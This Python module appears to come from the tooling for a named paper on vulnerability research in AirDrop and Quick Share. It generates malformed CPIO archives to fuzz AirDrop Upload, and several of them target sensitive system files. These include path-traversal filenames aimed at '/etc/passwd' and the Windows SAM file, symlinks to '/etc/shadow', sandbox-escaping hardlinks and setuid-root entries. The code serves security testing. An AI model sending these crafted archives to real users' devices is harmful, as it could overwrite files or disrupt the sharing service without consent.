# ============================================================================
# Paper:   Protocol Prying: Systematic Vulnerability Research in the Apple
#          AirDrop and Android Quick Share Proximity Transfer Protocols
# Venue:   WOOT'26 (20th USENIX WOOT Conference on Offensive Technologies)
# Authors: Arash Ale Ebrahim, Nils Ole Tippenhauer
# ============================================================================
"""
CPIO-layer mutator for AirDrop protocol.

Targets the odc (070707) CPIO archive format used in AirDrop Upload.
Mutations include:
  - Header field corruption (mode, uid, gid, filesize, namesize)
  - Directory traversal in entry names
  - Symlink/hardlink injection
  - Archive structure manipulation (missing trailer, duplicate entries)
  - Extra large entries for buffer overflow testing
  - Malformed magic bytes
"""

from __future__ import annotations

import copy
import random
import struct
import time
from typing import Optional

from ..core.corpus import AirDropInput


# ─── CPIO Constants ──────────────────────────────────────────

ODC_MAGIC = b"070707"
ODC_HEADER_SIZE = 76

# Interesting modes
MODE_FILE = 0o100644      # Regular file
MODE_DIR = 0o40755        # Directory
MODE_SYMLINK = 0o120777   # Symbolic link
MODE_SETUID = 0o104755    # SUID file
MODE_SETGID = 0o102755    # SGID file
MODE_WORLD_WRITE = 0o100666  # World-writable
MODE_EXEC = 0o100755      # Executable
MODE_BLOCK_DEV = 0o60660  # Block device
MODE_CHAR_DEV = 0o20666   # Character device
MODE_FIFO = 0o10644       # FIFO/pipe

INTERESTING_MODES = [
    MODE_FILE, MODE_DIR, MODE_SYMLINK, MODE_SETUID, MODE_SETGID,
    MODE_WORLD_WRITE, MODE_EXEC, MODE_BLOCK_DEV, MODE_CHAR_DEV,
    MODE_FIFO, 0, 0o777777, 0o100000, 0o177777,
]

INTERESTING_FILENAMES = [
    "../../../etc/passwd",
    "../../../tmp/pwned",
    "./../../../../../../tmp/pwned",
    "..\\..\\..\\windows\\system32\\config\\sam",
    "/etc/passwd",
    "/tmp/pwned",
    ".",
    "..",
    "./.",
    "./..",
    "./test\x00injected",
    "./a" * 1000,
    "./" + "A" * 65535,
    "./\x00\x00\x00",
    "./symlink_target",
    "./.hidden_file",
    "./../../Applications/Contacts.app/Contents/Info.plist",
    "./test.app/Contents/MacOS/test",
    "./__MACOSX/._test",
]


def _odc_entry(name_bytes: bytes, filedata: bytes, mode: int, ino: int,
               uid: int = 501, gid: int = 20, nlink: int = 1,
               mtime: int = 0, dev: int = 0, rdev: int = 0,
               namesize_override: int = None,
               filesize_override: int = None) -> bytes:
    """Build odc CPIO entry with optional size overrides for fuzzing."""
    ns = namesize_override if namesize_override is not None else len(name_bytes)
    fs = filesize_override if filesize_override is not None else len(filedata)

    hdr = (
        ODC_MAGIC
        + b"%06o" % (dev & 0o777777)
        + b"%06o" % (ino & 0o777777)
        + b"%06o" % (mode & 0o777777)
        + b"%06o" % (uid & 0o777777)
        + b"%06o" % (gid & 0o777777)
        + b"%06o" % (nlink & 0o777777)
        + b"%06o" % (rdev & 0o777777)
        + b"%011o" % (mtime & 0o77777777777)
        + b"%06o" % (ns & 0o777777)
        + b"%011o" % (fs & 0o77777777777)
    )
    return hdr + name_bytes + filedata


class CPIOMutator:
    """Protocol-aware CPIO archive mutator."""

    def mutate(self, inp: AirDropInput, num_mutations: int = 1) -> AirDropInput:
        """Apply CPIO-level mutations."""
        result = copy.deepcopy(inp)
        result.origin = "mutated"
        result.parent_id = inp.fingerprint()

        for _ in range(num_mutations):
            strategy = random.choice([
                "path_traversal", "mode_mutate", "size_mismatch",
                "magic_corrupt", "extra_entries", "no_trailer",
                "symlink_inject", "huge_entry", "duplicate_names",
                "null_in_name", "uid_gid_mutate", "nlink_mutate",
                "empty_archive", "nested_dirs", "device_inject",
                "namesize_desync",     # V6: namesize != actual name length
                "data_after_trailer",  # V6: data after TRAILER!!!
                "hardlink_attack",     # V6: hardlink with nlink>1, same ino
                "setuid_root",         # V6: setuid root file (5× processing)
            ])
            result.mutation_log.append(f"cpio:{strategy}")

            if strategy == "path_traversal":
                result.cpio_entries = self._path_traversal(result)

            elif strategy == "mode_mutate":
                result.cpio_entries = self._mode_mutate(result)

            elif strategy == "size_mismatch":
                result.cpio_entries = self._size_mismatch(result)

            elif strategy == "magic_corrupt":
                result.dvzip_raw = self._magic_corrupt(result)

            elif strategy == "extra_entries":
                result.cpio_entries = self._extra_entries(result)

            elif strategy == "no_trailer":
                result.cpio_entries = self._no_trailer(result)

            elif strategy == "symlink_inject":
                result.cpio_entries = self._symlink_inject(result)

            elif strategy == "huge_entry":
                result.cpio_entries = self._huge_entry(result)

            elif strategy == "duplicate_names":
                result.cpio_entries = self._duplicate_names(result)

            elif strategy == "null_in_name":
                result.cpio_entries = self._null_in_name(result)

            elif strategy == "uid_gid_mutate":
                result.cpio_entries = self._uid_gid_mutate(result)

            elif strategy == "nlink_mutate":
                result.cpio_entries = self._nlink_mutate(result)

            elif strategy == "empty_archive":
                result.cpio_entries = [("TRAILER!!!", b"", 0)]

            elif strategy == "nested_dirs":
                result.cpio_entries = self._nested_dirs(result)

            elif strategy == "device_inject":
                result.cpio_entries = self._device_inject(result)

            elif strategy == "namesize_desync":
                result.dvzip_raw = self._namesize_desync(result)
                result.cpio_entries = []

            elif strategy == "data_after_trailer":
                result.dvzip_raw = self._data_after_trailer(result)
                result.cpio_entries = []

            elif strategy == "hardlink_attack":
                result.dvzip_raw = self._hardlink_attack(result)
                result.cpio_entries = []

            elif strategy == "setuid_root":
                result.cpio_entries = self._setuid_root(result)

        return result

    def _path_traversal(self, inp: AirDropInput) -> list:
        """Inject path traversal in CPIO entry names."""
        name = random.choice(INTERESTING_FILENAMES)
        return [
            (".", b"", MODE_DIR),
            (name, inp.file_content, MODE_FILE),
        ]

    def _mode_mutate(self, inp: AirDropInput) -> list:
        """Set interesting file modes."""
        mode = random.choice(INTERESTING_MODES)
        return [
            (".", b"", MODE_DIR),
            (f"./{inp.filename}", inp.file_content, mode),
        ]

    def _size_mismatch(self, inp: AirDropInput) -> list:
        """Create entries where declared size != actual data size."""
        # We'll build raw CPIO with size override
        now = int(time.time())
        ar = bytearray()
        ar += _odc_entry(b".\x00", b"", mode=MODE_DIR, ino=1, nlink=3, mtime=now)

        actual_data = inp.file_content
        # Declare a different size than actual
        declared_size = random.choice([
            0,
            len(actual_data) * 2,
            len(actual_data) + 0x7FFFFFFF,
            len(actual_data) - 1,
            0xFFFFFFFF,
        ])
        fn = f"./{inp.filename}".encode("utf-8") + b"\x00"
        ar += _odc_entry(fn, actual_data, mode=MODE_FILE, ino=2, mtime=now,
                         filesize_override=declared_size)
        ar += _odc_entry(b"TRAILER!!!\x00", b"", mode=0, ino=0,
                         uid=0, gid=0, nlink=0, mtime=0)

        # Bypass normal CPIO building — set raw DVZip
        import zlib
        import struct as st
        data = bytes(ar)
        out = bytearray()
        off = 0
        while off < len(data):
            c = zlib.compress(data[off:off + 0x10000], 6)
            out += st.pack(">I", len(c)) + c
            off += 0x10000
        inp.dvzip_raw = bytes(out)
        return []  # cpio_entries not used when dvzip_raw is set

    def _magic_corrupt(self, inp: AirDropInput) -> bytes:
        """Corrupt the CPIO magic bytes."""
        from ..protocol.encoder import build_cpio, dvzip_compress
        cpio = build_cpio(inp.filename, inp.file_content)
        # Corrupt magic
        corruption = random.choice([
            b"\x00" * 6,      # Null magic
            b"070701",         # newc format magic (wrong format)
            b"070702",         # CRC format magic
            b"\xff\xff\xff\xff\xff\xff",
            b"070707"[::-1],   # Reversed
        ])
        cpio = corruption + cpio[6:]
        return dvzip_compress(cpio)

    def _extra_entries(self, inp: AirDropInput) -> list:
        """Add extra unexpected entries."""
        entries = [(".", b"", MODE_DIR)]
        entries.append((f"./{inp.filename}", inp.file_content, MODE_FILE))
        # Add extra junk entries
        for i in range(random.randint(1, 10)):
            name = random.choice([
                f"./extra_{i}.txt",
                f"./.hidden_{i}",
                f"./dir_{i}",
                f"../outside_{i}",
            ])
            data = random.choice([b"", b"FUZZ", b"\x00" * 100, b"\xff" * 100])
            mode = random.choice(INTERESTING_MODES)
            entries.append((name, data, mode))
        return entries

    def _no_trailer(self, inp: AirDropInput) -> list:
        """Archive without TRAILER!!! — test parser resilience."""
        return [
            (".", b"", MODE_DIR),
            (f"./{inp.filename}", inp.file_content, MODE_FILE),
            # No TRAILER!!! entry — encoder won't add it if we use raw
        ]

    def _symlink_inject(self, inp: AirDropInput) -> list:
        """Inject symlink entries."""
        target = random.choice([
            "/etc/passwd", "/tmp", "/dev/null",
            "../../../etc/shadow", "/Applications",
        ])
        return [
            (".", b"", MODE_DIR),
            ("./symlink", target.encode("utf-8"), MODE_SYMLINK),
            (f"./{inp.filename}", inp.file_content, MODE_FILE),
        ]

    def _huge_entry(self, inp: AirDropInput) -> list:
        """Create entries with very large data."""
        size = random.choice([0x10000, 0x100000, 0x1000000])
        huge_data = b"\x41" * min(size, 0x100000)  # Cap at 1MB actual
        return [
            (".", b"", MODE_DIR),
            (f"./{inp.filename}", huge_data, MODE_FILE),
        ]

    def _duplicate_names(self, inp: AirDropInput) -> list:
        """Multiple entries with the same name."""
        name = f"./{inp.filename}"
        return [
            (".", b"", MODE_DIR),
            (name, b"DATA1", MODE_FILE),
            (name, b"DATA2_OVERWRITE", MODE_FILE),
            (name, b"DATA3_OVERWRITE_AGAIN", MODE_FILE),
        ]

    def _null_in_name(self, inp: AirDropInput) -> list:
        """Null bytes in filenames."""
        name = f"./test\x00hidden.txt"
        return [
            (".", b"", MODE_DIR),
            (name, inp.file_content, MODE_FILE),
        ]

    def _uid_gid_mutate(self, inp: AirDropInput) -> list:
        """Interesting UID/GID values."""
        # Can't set UID/GID through entries list directly,
        # so we build raw CPIO
        now = int(time.time())
        uid = random.choice([0, 501, 65534, 0o777777])
        gid = random.choice([0, 20, 80, 65534, 0o777777])
        ar = bytearray()
        ar += _odc_entry(b".\x00", b"", mode=MODE_DIR, ino=1, nlink=3,
                         mtime=now, uid=uid, gid=gid)
        fn = f"./{inp.filename}".encode("utf-8") + b"\x00"
        ar += _odc_entry(fn, inp.file_content, mode=MODE_FILE, ino=2,
                         mtime=now, uid=uid, gid=gid)
        ar += _odc_entry(b"TRAILER!!!\x00", b"", mode=0, ino=0,
                         uid=0, gid=0, nlink=0, mtime=0)

        import zlib
        import struct as st
        data = bytes(ar)
        out = bytearray()
        off = 0
        while off < len(data):
            c = zlib.compress(data[off:off + 0x10000], 6)
            out += st.pack(">I", len(c)) + c
            off += 0x10000
        inp.dvzip_raw = bytes(out)
        return []

    def _nlink_mutate(self, inp: AirDropInput) -> list:
        """Interesting nlink values — test hardlink handling."""
        now = int(time.time())
        nlink = random.choice([0, 1, 2, 100, 0o777777])
        ar = bytearray()
        ar += _odc_entry(b".\x00", b"", mode=MODE_DIR, ino=1, nlink=nlink, mtime=now)
        fn = f"./{inp.filename}".encode("utf-8") + b"\x00"
        ar += _odc_entry(fn, inp.file_content, mode=MODE_FILE, ino=2,
                         nlink=nlink, mtime=now)
        ar += _odc_entry(b"TRAILER!!!\x00", b"", mode=0, ino=0,
                         uid=0, gid=0, nlink=0, mtime=0)

        import zlib
        import struct as st
        data = bytes(ar)
        out = bytearray()
        off = 0
        while off < len(data):
            c = zlib.compress(data[off:off + 0x10000], 6)
            out += st.pack(">I", len(c)) + c
            off += 0x10000
        inp.dvzip_raw = bytes(out)
        return []

    def _nested_dirs(self, inp: AirDropInput) -> list:
        """Deeply nested directory structure."""
        entries = [(".", b"", MODE_DIR)]
        depth = random.randint(10, 100)
        path = "."
        for i in range(depth):
            path += f"/d{i}"
            entries.append((path, b"", MODE_DIR))
        entries.append((path + "/payload.txt", inp.file_content, MODE_FILE))
        return entries

    def _device_inject(self, inp: AirDropInput) -> list:
        """Inject device file entries."""
        return [
            (".", b"", MODE_DIR),
            ("./dev_null", b"", MODE_CHAR_DEV),
            ("./dev_block", b"", MODE_BLOCK_DEV),
            (f"./{inp.filename}", inp.file_content, MODE_FILE),
        ]

    def _namesize_desync(self, inp: AirDropInput) -> bytes:
        """V6: namesize field doesn't match actual name length.

        RE finding: BOMFSObjectNewFromPath takes attacker-controlled paths
        from CPIO. namesize desync can cause the C parser to read past the
        name buffer into subsequent data, or truncate the name.
        """
        now = int(time.time())
        ar = bytearray()
        ar += _odc_entry(b".\x00", b"", mode=MODE_DIR, ino=1, nlink=3, mtime=now)

        fn = f"./{inp.filename}".encode("utf-8") + b"\x00"
        actual_ns = len(fn)
        # Choose a desynced namesize
        fake_ns = random.choice([
            0,                          # Zero namesize
            1,                          # Way too small
            actual_ns - 1,              # Off by one (short)
            actual_ns + 1,              # Off by one (long)
            actual_ns + 100,            # Overread into data
            actual_ns + 0x10000,        # Huge overread
            0o777777,                   # Max octal 6-digit value
        ])
        ar += _odc_entry(fn, inp.file_content, mode=MODE_FILE, ino=2, mtime=now,
                         namesize_override=fake_ns)
        ar += _odc_entry(b"TRAILER!!!\x00", b"", mode=0, ino=0,
                         uid=0, gid=0, nlink=0, mtime=0)

        import zlib
        import struct as st
        data = bytes(ar)
        out = bytearray()
        off = 0
        while off < len(data):
            c = zlib.compress(data[off:off + 0x10000], 6)
            out += st.pack(">I", len(c)) + c
            off += 0x10000
        return bytes(out)

    def _data_after_trailer(self, inp: AirDropInput) -> bytes:
        """V6: Include valid CPIO entries AFTER TRAILER!!!

        RE finding: Some CPIO parsers stop at TRAILER, others don't.
        Data after trailer exercises error recovery paths.
        """
        now = int(time.time())
        ar = bytearray()
        ar += _odc_entry(b".\x00", b"", mode=MODE_DIR, ino=1, nlink=3, mtime=now)
        fn = f"./{inp.filename}".encode("utf-8") + b"\x00"
        ar += _odc_entry(fn, inp.file_content, mode=MODE_FILE, ino=2, mtime=now)
        ar += _odc_entry(b"TRAILER!!!\x00", b"", mode=0, ino=0,
                         uid=0, gid=0, nlink=0, mtime=0)
        # Add entries AFTER the trailer
        ar += _odc_entry(b"./post_trailer.txt\x00", b"HIDDEN DATA\n", mode=MODE_FILE,
                         ino=3, mtime=now)
        # Maybe add another trailer
        if random.random() < 0.5:
            ar += _odc_entry(b"TRAILER!!!\x00", b"", mode=0, ino=0,
                             uid=0, gid=0, nlink=0, mtime=0)

        import zlib
        import struct as st
        data = bytes(ar)
        out = bytearray()
        off = 0
        while off < len(data):
            c = zlib.compress(data[off:off + 0x10000], 6)
            out += st.pack(">I", len(c)) + c
            off += 0x10000
        return bytes(out)

    def _hardlink_attack(self, inp: AirDropInput) -> bytes:
        """V6: Create hardlinks via shared inode numbers + nlink > 1.

        RE finding: BOM library handles hardlinks by inode number.
        Two entries with same ino but nlink>1 creates a hardlink.
        """
        now = int(time.time())
        ar = bytearray()
        ar += _odc_entry(b".\x00", b"", mode=MODE_DIR, ino=1, nlink=3, mtime=now)
        # Two files with same inode = hardlink
        shared_ino = 42
        fn1 = b"./original.txt\x00"
        fn2 = b"./hardlink.txt\x00"
        ar += _odc_entry(fn1, inp.file_content, mode=MODE_FILE, ino=shared_ino,
                         nlink=2, mtime=now)
        ar += _odc_entry(fn2, b"", mode=MODE_FILE, ino=shared_ino,
                         nlink=2, mtime=now)
        # Also try linking to targets outside the sandbox
        fn3 = random.choice([
            b"./link_to_etc\x00",
            b"../../../etc/passwd\x00",
        ])
        ar += _odc_entry(fn3, b"", mode=MODE_FILE, ino=shared_ino,
                         nlink=3, mtime=now)
        ar += _odc_entry(b"TRAILER!!!\x00", b"", mode=0, ino=0,
                         uid=0, gid=0, nlink=0, mtime=0)

        import zlib
        import struct as st
        data = bytes(ar)
        out = bytearray()
        off = 0
        while off < len(data):
            c = zlib.compress(data[off:off + 0x10000], 6)
            out += st.pack(">I", len(c)) + c
            off += 0x10000
        return bytes(out)

    def _setuid_root(self, inp: AirDropInput) -> list:
        """V6: SetUID root file — confirmed 7.7s processing (5× normal).

        RE finding: SUID files cause extended processing in sharingd's
        security validation code.
        """
        return [
            (".", b"", MODE_DIR),
            (f"./{inp.filename}", inp.file_content, MODE_SETUID),
        ]
